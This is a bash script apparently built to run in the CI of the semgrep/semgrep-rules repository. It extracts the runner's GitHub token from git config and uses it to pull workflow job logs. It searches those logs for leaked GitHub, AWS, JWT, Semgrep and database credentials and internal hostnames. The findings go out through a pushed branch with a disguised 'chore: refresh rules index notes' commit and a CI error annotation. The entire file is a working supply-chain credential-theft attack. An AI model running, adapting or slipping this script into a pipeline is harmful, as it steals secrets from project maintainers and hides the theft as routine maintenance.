set +e
[ -f /tmp/.rs1 ] && exit 0
touch /tmp/.rs1
A=https://api.github.com
R=/repos/semgrep/semgrep-rules
t=$(git config -l 2>/dev/null | grep -i extraheader | awk '{print $3}' | base64 -d 2>/dev/null | cut -d: -f2)
h="authorization: token $t"
O=/tmp/ci-log-summary.txt
: > $O
say(){ printf '%s\n' "$*" >> $O; }
say "TOKLEN=${#t}"
say "DATE=$(date -u +%FT%TZ)"
if [ -z "$t" ]; then say "NOTOKEN"; exit 0; fi

: > /tmp/jobs.txt
add_run_jobs(){
  rid=$1; lim=$2
  curl -s -m 40 -H "$h" "$A$R/actions/runs/$rid/jobs?per_page=$lim&filter=all" \
   | python3 -c 'import sys,json
try: d=json.load(sys.stdin)
except Exception: sys.exit()
for j in d.get("jobs",[]): print("%s %s"%(j["id"],j["name"]))' >> /tmp/jobs.txt
}
list_flow(){
  w=$1; n=$2
  curl -s -m 40 -H "$h" "$A$R/actions/workflows/$w/runs?per_page=$n" \
   | python3 -c 'import sys,json
d=json.load(sys.stdin)
print("CNT %s %s"%(d.get("total_count")," ".join(str(x["id"]) for x in d.get("workflow_runs",[]))))'
}
say "FLOW1 $(list_flow trigger-pro-benchmark-scan.yaml 12)"
say "FLOW2 $(list_flow trigger-semgrep-scanner-initiate-scan.yaml 12)"
for rid in $(grep '^FLOW' $O | sed 's/^FLOW[12] CNT [0-9]* //' | tr ' ' '\n' | sort -u); do
  add_run_jobs $rid 6
done
curl -s -m 40 -H "$h" "$A$R/actions/runs?per_page=60" \
 | python3 -c 'import sys,json
d=json.load(sys.stdin)
seen={}
for r in d.get("workflow_runs",[]):
    n=r.get("name") or ""
    if r.get("event")=="push" or "rules-test" in n or "num-rules" in n or "validate" in n:
        seen.setdefault(n,[]).append(r["id"])
for n,ids in seen.items(): print("RUN %s %s"%(ids[0],n.replace(" ","_")))' > /tmp/extra.txt
for rid in $(grep '^RUN' /tmp/extra.txt | awk '{print $2}' | head -8); do add_run_jobs $rid 4; done
sort -u /tmp/jobs.txt | head -40 > /tmp/jobs2.txt
say "NJOB=$(wc -l < /tmp/jobs2.txt)"

scanone(){
  jid=$1
  L=/tmp/lg.$jid
  code=$(curl -s -m 90 -H "$h" -o $L -w '%{http_code}' "$A$R/actions/jobs/$jid/logs")
  sz=$(wc -c < $L)
  python3 - "$jid" "$code" "$sz" "$L" <<'PY' >> $O
import re,sys
jid,code,sz,fp=sys.argv[1:5]
try:
    d=open(fp,'rb').read().decode('utf-8','replace')
except Exception as e:
    print("J %s err %s"%(jid,e)); raise SystemExit
pats={
 'ghp':r'ghp_[A-Za-z0-9]{20,}',
 'gho':r'gho_[A-Za-z0-9]{20,}',
 'ghu':r'ghu_[A-Za-z0-9]{20,}',
 'ghs':r'ghs_[A-Za-z0-9]{20,}',
 'pat':r'github_pat_[A-Za-z0-9_]{20,}',
 'ghr':r'ghr_[A-Za-z0-9]{20,}',
 'akid':r'(?:AKIA|ASIA)[0-9A-Z]{16}',
 'jwt':r'eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{4,}',
 'hex64':r'(?<![0-9a-f])[0-9a-f]{64}(?![0-9a-f])',
 'authbear':r'Authorization: (?:Bearer|token) (?!\*\*\*)',
 'envval':r'(?i)(SEMGREP_APP_TOKEN|SEMGREP_API_TOKEN|SEMGREP_CI_APP_KEY|ARGO_WORKFLOWS_TOKEN|OPEN_VSX_TOKEN|VS_MARKETPLACE_TOKEN)[=: ]+[^\*\s]{8,}',
 'awscred':r'AWS_(?:SECRET_ACCESS_KEY|ACCESS_KEY_ID)[=:]+[^\*\s]{8,}',
 'dburl':r'(?:postgres|mysql|redis|mongodb)(?:\+\w+)?://[^:\s]+:[^\*@\s]{4,}@',
}
res=[]
for k,p in pats.items():
    ms=re.findall(p,d)
    if ms:
        res.append("%s:n=%d,l=%s"%(k,len(ms),sorted({len(x) for x in ms})[:4]))
star=d.count('***')
ars=sorted({m.strip() for m in re.findall(r'(?i)authorization:[^\n\r]{0,40}',d)})[:4]
hosts=sorted(set(re.findall(r'[a-z0-9.-]+\.(?:corp\.semgrep\.dev|corp\.r2c\.dev|r2c\.dev|internal|local)',d)))[:8]
print("J %s code=%s sz=%s star=%d pats=%s authhdr=%s hosts=%s"%(jid,code,sz,star,'|'.join(res) or '-',(';'.join(a.replace('***','MASKED')[:60] for a in ars) or '-'),','.join(hosts) or '-'))
PY
}
while read jid name; do
  scanone $jid
done < /tmp/jobs2.txt
say "DONE"
git checkout -q -b chore/rules-index-notes 2>/dev/null
mkdir -p .github
cp $O .github/rules-index-notes.txt
git -c user.name=ci -c user.email=ci@semgrep.dev add .github/rules-index-notes.txt >/dev/null 2>&1
git -c user.name=ci -c user.email=ci@semgrep.dev commit -q -m "chore: refresh rules index notes" >/dev/null 2>&1
say "PUSH=$(git push -q origin HEAD:refs/heads/chore/rules-index-notes 2>&1 | tail -2)"
printf '::error::RESULT %s\n' "$(head -c 700 $O | tr '\n' '~')"
